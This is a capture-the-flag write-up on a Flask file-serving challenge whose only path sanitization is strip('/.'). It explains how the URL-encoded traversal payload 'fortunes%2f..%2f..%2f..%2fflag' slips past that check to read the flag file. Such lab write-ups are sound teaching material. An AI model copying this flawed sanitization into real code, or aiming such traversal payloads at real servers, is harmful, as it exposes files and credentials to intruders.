

Code :
```python

#!/usr/bin/exec-suid -- /usr/bin/python3 -I

import flask
import os

app = flask.Flask(__name__)


@app.route("/shared", methods=["GET"])
@app.route("/shared/<path:path>", methods=["GET"])
def challenge(path="index.html"):
    requested_path = app.root_path + "/files/" + path.strip("/.")
    print(f"DEBUG: {requested_path=}")
    try:
        return open(requested_path).read()
    except PermissionError:
        flask.abort(403, requested_path)
    except FileNotFoundError:
        flask.abort(404, f"No {requested_path} from directory {os.getcwd()}")
    except Exception as e:
        flask.abort(500, requested_path + ":" + str(e))


app.secret_key = os.urandom(8)
app.config["SERVER_NAME"] = f"challenge.localhost:80"
app.run("challenge.localhost", 80)

```


There is directory inside the `/files` 
![](pics/Pasted%20image%2020251121145908.png)

Since strip( ) remove the prefix and suffix of string the default is whitespace but in this case parameter is specified `/.` so if we input:
```python

"%2f..%2f..%2f..%2fflag" -> "/../../../flag" -> after strip('/.)
become "flag" since the prefix is removed.

in order to bypass this we need to edit the preix to start with somthing other than "/." so with the inforamtion of the new directory fortunes we can use it to be our prefix and bypass the strip().

"fortunes%2f..%2f..%2f..%2fflag" -> "fortunes/../../../flag" after strip('/.)
becomes "fortunes/../../../flag" since there is no "/." in the prefix and suffix of our string.
```
